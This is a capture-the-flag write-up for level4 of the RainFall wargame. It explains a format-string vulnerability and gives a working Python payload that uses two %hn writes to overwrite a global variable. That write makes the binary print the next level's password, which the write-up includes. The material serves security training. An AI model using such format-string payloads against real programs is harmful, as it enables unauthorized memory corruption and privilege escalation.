# level4

---

```text
RainFall – level4 exploit (format string → auto cat level5 pass)

Summary
- Vuln: `n()` reads from stdin then calls `p(buf)`, and `p()` does `printf(buf);` → format string.
- Condition: if global `m == 16930116` (`0x01025544`), `n()` runs:
  `system("/bin/cat /home/user/level5/.pass");`

1) Get &m in gdb
  gdb ./level4
  (gdb) b n
  (gdb) run
  (gdb) p &m

On RainFall:
  &m = 0x8049810        # call this M

2) Find format index (position of our string on stack)
Exit gdb, then from shell:

  python -c 'print "AAAA." + "%x."*40' | ./level4

Look for `41414141` in the output and count its position; here it is at position 12:
  → IDX0 = 12
  → IDX1 = IDX0 + 1 = 13

Confirm:

  python -c 'print "AAAA.%12$x"' | ./level4
  # expect: AAAA.41414141

3) Plan the write for m = 0x01025544
Target: 16930116 = 0x01025544

Split into 2×16-bit halves:
  LOW  = 0x5544 = 21828
  HIGH = 0x0102 = 258

Addresses:
  M_LO = 0x8049810          # &m
  M_HI = 0x8049812          # &m + 2

We will use 2 × %hn:
- First %hn at M_LO writes LOW.
- Second %hn at M_HI writes HIGH using wrap-around.

We use two `%hn` writes (16 bits each) instead of one `%n` (32 bits) so that we can control the low and high 16‑bit halves of `m` separately, using manageable padding values.

Account for already-printed bytes: we place 2 addresses (8 bytes) before format text:
  PAD1 = LOW  - 8              = 21820
  PAD2 = (HIGH - LOW) & 0xffff = 43966

4) Final payload (one-shot)
Run from shell (not gdb):

  python -c 'import struct
M     = 0x8049810
M_LO  = M
M_HI  = M + 2
IDX0  = 12
IDX1  = IDX0 + 1
PAD1  = 21820
PAD2  = 43966
payload  = struct.pack(\"<I\", M_LO)
payload += struct.pack(\"<I\", M_HI)
payload += \"%%%dc\"   % PAD1
payload += \"%%%d$hn\" % IDX0
payload += \"%%%dc\"   % PAD2
payload += \"%%%d$hn\" % IDX1
print payload' | ./level4

Result
- This sets `m = 0x01025544`.
- `n()` then calls `system(\"/bin/cat /home/user/level5/.pass\");`.
- The level5 password is printed directly.

Here:

- `M_LO` / `M_HI` are the low and high 16‑bit halves of `m`.
- `PAD1` prints just enough characters to reach `LOW`.
- `PAD2` then wraps and advances from `LOW` up to `HIGH`.
- `%IDX0$hn` and `%IDX1$hn` write those 16‑bit values into `M_LO` and `M_HI`.

pass: 0f99ba5e9c446258a69b290407a6c60859e9c2d25b26575cafc9ae6d75e9456a
```
